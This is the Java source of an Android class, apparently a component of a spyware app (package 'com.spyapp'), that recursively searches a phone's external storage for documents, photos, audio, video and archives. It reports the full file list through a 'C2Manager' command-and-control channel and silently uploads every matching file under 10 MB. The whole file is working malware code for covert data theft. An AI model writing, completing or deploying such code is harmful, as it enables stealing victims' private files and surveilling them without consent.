package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Environment;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.File;
import java.util.ArrayList;
import java.util.List;

/**
 * File System Collector
 * Discovers and harvests documents, media, downloads
 */
public class FileCollector {
    
    private static final String TAG = "FileCollector";
    private final Context context;
    private final C2Manager c2Manager;
    
    // Target file extensions
    private static final String[] TARGET_EXTENSIONS = {
        ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".txt", 
        ".jpg", ".jpeg", ".png", ".gif", ".mp4", ".mp3", ".zip"
    };
    
    public FileCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
    }
    
    /**
     * Scans external storage for interesting files and sends file list
     */
    public void collect() {
        if (!checkPermissions()) {
            Log.w(TAG, "Storage permissions not granted");
            return;
        }
        
        try {
            JSONArray filesArray = new JSONArray();
            
            // Scan common directories
            File externalStorage = Environment.getExternalStorageDirectory();
            List<File> interestingFiles = new ArrayList<>();
            
            scanDirectory(externalStorage, interestingFiles, 3); // Max depth 3
            
            for (File file : interestingFiles) {
                JSONObject fileJson = new JSONObject();
                fileJson.put("path", file.getAbsolutePath());
                fileJson.put("name", file.getName());
                fileJson.put("size", file.length());
                fileJson.put("modified", file.lastModified());
                filesArray.put(fileJson);
                
                // Optionally upload small files automatically
                if (file.length() < 10 * 1024 * 1024) { // < 10MB
                    c2Manager.uploadFile(file, "files");
                }
            }
            
            JSONObject json = new JSONObject();
            json.put("files", filesArray);
            json.put("count", filesArray.length());
            
            c2Manager.sendTelemetry("files", json);
            Log.d(TAG, "File list transmitted: " + filesArray.length() + " files");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect files", e);
        }
    }
    
    private void scanDirectory(File directory, List<File> results, int maxDepth) {
        if (maxDepth == 0 || directory == null || !directory.isDirectory()) {
            return;
        }
        
        try {
            File[] files = directory.listFiles();
            if (files == null) return;
            
            for (File file : files) {
                if (file.isDirectory()) {
                    // Skip system directories
                    String name = file.getName();
                    if (!name.startsWith(".") && !name.equals("Android")) {
                        scanDirectory(file, results, maxDepth - 1);
                    }
                } else if (file.isFile() && isTargetFile(file)) {
                    results.add(file);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to scan directory: " + directory.getPath(), e);
        }
    }
    
    private boolean isTargetFile(File file) {
        String name = file.getName().toLowerCase();
        for (String ext : TARGET_EXTENSIONS) {
            if (name.endsWith(ext)) {
                return true;
            }
        }
        return false;
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
